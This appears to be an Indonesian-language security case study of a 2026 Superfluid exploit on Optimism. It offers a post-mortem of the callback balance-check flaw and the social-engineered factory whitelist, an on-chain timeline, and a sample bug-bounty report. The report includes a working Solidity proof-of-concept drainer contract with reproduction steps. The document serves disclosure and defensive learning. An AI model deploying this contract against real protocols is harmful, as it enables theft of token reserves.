# Case Study: Exploit Superfluid di Optimism (Nov–Des 2026)

Studi kasus gabungan: bedah teknis *post-mortem* (root cause, kontrak penyerang, dan jejak on-chain) serta contoh **bug report** yang bisa diajukan seandainya celah ini ditemukan lebih dulu sebelum dieksploitasi.

> [!NOTE]
> Konten di bawah disusun dari laporan resmi [Superfluid Security Council (7 Des 2026)](https://forum.superfluid.org/t/security-council-incident-report-super-token-reserves-drained-on-optimism/1791), source code [`superfluid-org/protocol-monorepo`](https://github.com/superfluid-org/protocol-monorepo), kontrak terverifikasi di Sourcify (Optimism chain ID `10`), serta data transaksi RPC Optimism Mainnet.

---

## Ringkasan Insiden

- **Waktu serangan:** 26 Nov 2026 (OPx) & 3–4 Des 2026 (8 Super Token lain)
- **Jaringan:** Optimism Mainnet
- **Total kerugian:** ~\$950.000 (~\$926.000 dari reserve 9 Super Token, ~\$25.000 dari pool DEX)
- **Akar masalah (2 lapis):**
  1. **Social engineering** melalui [GitHub issue #2248](https://github.com/superfluid-org/protocol-monorepo/issues/2248) untuk meloloskan factory Super App ke whitelist mainnet.
  2. **Bug logika protokol** pada `ConstantFlowAgreementV1` dan `AgreementLibrary`: Super App dapat membuka stream keluar berkecepatan tinggi di dalam termination callback (`afterAgreementTerminated` / `DELETE_FLOW`) tanpa saldo, dan protokol hanya men-jail app tanpa me-revert transaksi maupun menghentikan stream keluar tersebut.

---

## Bagian 1 — Bedah Teknis (Post-Mortem)

### 1.1 Akar Masalah di Protokol Superfluid

Celah muncul dari interaksi tiga perilaku di `packages/ethereum-contracts/contracts`:

1. **Cek saldo dilewati saat callback (`ConstantFlowAgreementV1.sol`)**
   Di [`_createFlow`](https://github.com/superfluid-org/protocol-monorepo/blob/dev/packages/ethereum-contracts/contracts/agreements/ConstantFlowAgreementV1.sol), CFA memanggil `_requireAvailableBalance`:
   ```solidity
   function _requireAvailableBalance(
       ISuperfluidToken token,
       address flowSender,
       ISuperfluid.Context memory currentContext
   ) private view {
       // do not enforce balance checks during callbacks for the appCreditToken
       if (currentContext.callType != ContextDefinitions.CALL_INFO_CALL_TYPE_APP_CALLBACK ||
           address(currentContext.appCreditToken) != address(token)) {
           (int256 availableBalance,,) = token.realtimeBalanceOf(flowSender, currentContext.timestamp);
           if (availableBalance < 0) revert CFA_INSUFFICIENT_BALANCE();
       }
   }
   ```
   Selama berada di dalam callback Super App untuk token yang sama (`appCreditToken == token`), pengecekan `availableBalance < 0` dilewati—sehingga stream keluar dengan `flowRate` jutaan token/detik tetap bisa dibuat walau saldo app `0`.

2. **Credit di-clamp ke `0`, tapi stream keluar tetap aktif (`AgreementLibrary.sol`)**
   Pada `DELETE_FLOW`, `appCreditGranted = 0`. Setelah `afterAgreementTerminated` selesai, `AgreementLibrary.callAppAfterCallback` memanggil `_adjustNewAppCreditUsed(0, appCreditUsed)`, meng-clamp kredit ke `[0, 0]`. Stream keluar yang dibuat di dalam callback sudah tercatat aktif di storage, dan `availableBalance` milik Super App langsung negatif menanggung deposit stream tersebut.

3. **Insolvensi pada `DELETE_FLOW` tidak me-revert transaksi (`ConstantFlowAgreementV1.sol`)**
   Di akhir `_changeFlowToApp`:
   ```solidity
   if (availableBalance < 0) {
       if (optype == FlowChangeType.DELETE_FLOW) {
           newCtx = ISuperfluid(msg.sender).jailApp(
               newCtx,
               ISuperApp(flowParams.receiver),
               SuperAppDefinitions.APP_RULE_NO_CRITICAL_RECEIVER_ACCOUNT);
           int256 userDamageAmount = AgreementLibrary.min(-availableBalance, -appCreditDelta);
           token.settleBalance(flowParams.sender, -userDamageAmount);
           token.settleBalance(flowParams.receiver, userDamageAmount);
       } else {
           revert ISuperfluid.APP_RULE(SuperAppDefinitions.APP_RULE_NO_CRITICAL_RECEIVER_ACCOUNT);
       }
   }
   ```
   - Untuk `CREATE_FLOW` dan `UPDATE_FLOW`, transaksi langsung di-revert.
   - Untuk `DELETE_FLOW` (termination callback yang dirancang *non-revert* agar likuidasi/penutupan stream tidak macet), app hanya di-jail (`APP_RULE 12`). **Status jail tidak menutup stream keluar yang baru saja dibuat**, sehingga jutaan token/detik tetap mengalir ke penerima sebelum Sentinel sempat melikuidasi.

```
deleteFlow(Attacker -> App)
  │
  ├─► afterAgreementTerminated (onInFlowDeleted)
  │     └─► createFlow(App -> Treasury, rate = 2.75M token/detik)
  │           └─► _requireAvailableBalance() DILEWATI (dalam callback)
  │           └─► stream keluar AKTIF di state
  │
  └─► Kembali ke _changeFlowToApp(DELETE_FLOW)
        ├─► availableBalance(App) < 0 terdeteksi
        ├─► DELETE_FLOW -> TIDAK REVERT, hanya jailApp(App, 12)
        └─► Transaksi SUKSES! Stream 2.75M token/detik mengalir ke penyerang
```

### 1.2 Rekayasa Sosial & Kontrak Penyerang

Perbandingan source terverifikasi di Sourcify (Optimism):

- **V1 (`0xe684dA181b49156d602b814FFfd4C5De6fD52132`, 22 Okt 2026):** `StreamSubscription` bersih (hanya langganan CFA + distribusi GDA). Meminta whitelist EOA, ditolak pada 18 Nov karena kebijakan baru mewajibkan *immutable factory*.
- **V2 (`0x6cA78f9e0AE954d0fef601340433937a5A9F1B40`, disetujui 20 Nov 2026):** Repo dijadikan **private** dan factory non-upgradable dipasang. Penyerang menambahkan boilerplate wajar (ERC-721 membership NFT, kode promo, `maxSubscribers`, `rescueToken`) beserta pemicu tersembunyi:
  - `setTreasuryProgram(address treasury_, int96 rate_)`: owner bisa menyetel `treasury` dan `treasuryRate` tanpa batas atas (default nonaktif karena `treasury == address(0)`).
  - `onInFlowDeleted` memanggil `_engageTreasuryStream`, membuka `CFA.createFlow(token, treasury, treasuryRate)` di dalam termination callback dengan komentar *"Wrapped in try/catch: this callback must not revert"*.
  - Fungsi `factory.create(...)` bersifat permissionless; total **14 Super App** di-deploy dari factory ini untuk ke-9 token korban.

### 1.3 Jejak On-Chain (Optimism)

Penyerang memakai `treasuryRate = 0x02468acf13579be01fdb97` (**2.750.977,8651 token/detik**):

| Tanggal (UTC) | Blok | Peristiwa / Tx |
|---|---|---|
| 20 Nov `16:13:09` | `159796206` | Whitelist factory `0x6cA7...1B40` (`0xa29b4634...`) |
| 26 Nov `01:31:59` | `160028971` | Deploy `OPx_app1` (`0x1635...1096`) |
| 26 Nov `04:04:23` | `160033543` | Wallet `0x770c...0bdd` buka stream masuk kecil ke `OPx_app1` |
| 26 Nov `04:04:27` | `160033545` | `setTreasuryProgram(0x770c...0bdd, 2.75M OP/s)` |
| 26 Nov `04:19:01` | `160033982` | `0x770c...` tutup stream (`0xf206c97d...`) → stream keluar 2,75M OPx/s aktif + `Jail(app, 12)` |
| 26 Nov `04:19:13` | `160033988` | **12 detik kemudian**, `OPx.downgrade()` (`0x04cd66b7...`) menguras **11.790.955,1966 OP** |
| 26 Nov `04:24:11` | `160034137` | Sentinel melikuidasi stream (`0x38bea149...`, 310 detik setelah aktif); `rewardAccount` menanggung bailout akuntansi **40,46B OPx** |
| 26 Nov `04:26–04:27` | — | Penyerang menghapus isi GitHub issue #2248 menjadi `"."` |
| 3 Des `23:47:45–47` | `160371444–5` | Kontrak otomasi `0x047c...f3ad` deploy `ETHx_app1` (`0x9011...d788`), lalu buat & hapus stream `1 wei/s` dalam 1 tx (`0xce826a97...`) |
| 3 Des `23:48:19` | `160371461` | Sentinel melikuidasi 32 detik kemudian (`0xac1e9d3f...`), namun `0x047c...` sudah mengakumulasi **88,03M ETHx** tak berjaminan |
| 3 Des `23:57:59` | `160371751` | `0x047c...` menguras **24,5485 ETH** (`0x7bfd59b3...`); sisa token tak berjaminan dijual ke DEX |
| 4 Des `13:41:03` | `160396443` | Izin factory dicabut (`0xd0145dad...`) |

**Token Optimism terdampak:** OPx (~11,79M OP / \$862k), ETHx (~24,55 ETH / \$38,9k), USDCx-USDC.e (~14.066 / \$14,1k), DAIx (~7.216 / \$7,2k), USDCx-native (~1.437 / \$1,4k), USDGLOx (~1.220 / \$1,2k), GIVx (~4,25M / \$720), WBTCx (~0,00543 / \$280), wstETHx (~0,0477 / \$94).

---

## Bagian 2 — Contoh Bug Report (Jika Ditemukan Sebelum Eksploit)

Format mengikuti [templates/report.md](../../templates/report.md) untuk pengajuan ke platform seperti Immunefi.

### Judul
**Super App dapat membuka stream keluar tak berjaminan di dalam termination callback untuk menguras seluruh reserve Super Token**

### Ringkasan
Pada `ConstantFlowAgreementV1._changeFlowToApp`, pemeriksaan saldo `_requireAvailableBalance` dilewati selama eksekusi callback Super App. Pada `CREATE_FLOW` dan `UPDATE_FLOW`, defisit saldo di akhir callback memicu revert; namun pada `DELETE_FLOW`, protokol hanya men-jail Super App tanpa membatalkan transaksi. Sebuah Super App dapat memanfaatkan `afterAgreementTerminated` untuk membuka outgoing stream berkecepatan jutaan token/detik tanpa saldo dan menguras 100% reserve underlying token melalui `downgrade()`.

### Aset Terdampak
- `ConstantFlowAgreementV1.sol` (`_createFlow`, `_requireAvailableBalance`, `_changeFlowToApp`)
- `AgreementLibrary.sol` (`callAppAfterCallback`, `_adjustNewAppCreditUsed`)

### Severity
- **Rating:** Critical
- **CVSS 3.1:** `9.3` — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:N/I:H/A:H`
- **CWE:** `CWE-840` (Business Logic Errors)

### Proof of Concept (Solidity)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.23;

import {
    ISuperfluid,
    ISuperToken,
    IConstantFlowAgreementV1
} from "@superfluid-finance/ethereum-contracts/contracts/interfaces/superfluid/ISuperfluid.sol";
import { CFASuperAppBase } from "@superfluid-finance/ethereum-contracts/contracts/apps/CFASuperAppBase.sol";
import { SuperTokenV1Library } from "@superfluid-finance/ethereum-contracts/contracts/apps/SuperTokenV1Library.sol";

contract InsolventDrainApp is CFASuperAppBase {
    using SuperTokenV1Library for ISuperToken;

    address public immutable attacker;
    int96 public immutable drainRate;

    constructor(ISuperfluid host_, address attacker_, int96 drainRate_) CFASuperAppBase(host_) {
        attacker = attacker_;
        drainRate = drainRate_;
    }

    function onInFlowDeleted(
        ISuperToken token,
        address,
        int96,
        uint256,
        bytes calldata ctx
    ) internal override returns (bytes memory) {
        IConstantFlowAgreementV1 cfa = IConstantFlowAgreementV1(
            address(HOST.getAgreementClass(CFAV1_TYPE))
        );
        bytes memory callData = abi.encodeCall(
            IConstantFlowAgreementV1.createFlow,
            (token, attacker, drainRate, new bytes(0))
        );
        (bytes memory newCtx, ) = HOST.callAgreementWithContext(cfa, callData, "0x", ctx);
        return newCtx;
    }
}

contract Exploiter {
    using SuperTokenV1Library for ISuperToken;

    function trigger(ISuperToken token, InsolventDrainApp app) external {
        token.createFlow(address(app), 1);
        token.deleteFlow(address(this), address(app));
    }

    function withdraw(ISuperToken token, uint256 reserveAmount) external {
        token.downgrade(reserveAmount);
    }
}
```

### Langkah Reproduksi
1. Deploy `InsolventDrainApp` dengan `drainRate = 3_000_000e18` dan daftarkan dengan `activateOnDeleted = true` (saldo app = `0`).
2. Panggil `Exploiter.trigger(token, app)`: buka stream `1 wei/s` ke `app` dan langsung hapus dalam 1 transaksi.
3. Transaksi sukses meski `Host.Jail(app, 12)` terpancar; stream keluar `3_000_000e18/s` menuju `attacker` aktif.
4. Setelah beberapa detik, saldo Super Token `attacker` melebihi total reserve; panggil `downgrade()` untuk menarik seluruh underlying token.

### Dampak
- Kehilangan 100% reserve wrapped Super Token melalui `downgrade()`.
- Kerugian LP DEX akibat penjualan token tak berjaminan.
- Pembebanan defisit bailout pada `rewardAccount` saat Sentinel melikuidasi stream app.

### Rekomendasi Perbaikan
1. Larang pembuatan atau penambahan kewajiban stream keluar (`createFlow` / kenaikan `flowRate`) di dalam termination callback ketika `appCreditGranted == 0` atau menyebabkan `availableBalance < 0`—jangan hanya mengandalkan `jailApp` setelah state stream baru telanjur tersimpan.
2. Audit callback terminasi pada `GeneralDistributionAgreementV1` untuk memastikan tidak ada celah pengecekan saldo serupa.
3. Wajibkan audit/kode publik saat proses whitelist factory Super App dan tolak setter admin yang bisa membuka stream keluar dari dalam callback.

---

## Pelajaran untuk Bug Hunter

1. **Kombinasi "skip check di callback" + "path tidak boleh revert" sangat berbahaya:** Jalur *liquidation* atau *termination* memang harus aman dari DoS, tapi tidak boleh mengizinkan pembuatan liabilitas baru tanpa pengecekan solvensi keras.
2. **State flag (`jail`, `pause`) bukan rollback:** Flag hukuman di akhir eksekusi tidak membatalkan perubahan state yang sudah ditulis sebelum flag diset.
3. **Periksa diff antar-revisi:** Dalam review kode atau program bounty, fitur baru yang tampak masuk akal (`treasury` opsional) sering menjadi tempat penyembunyian pemicu bug.
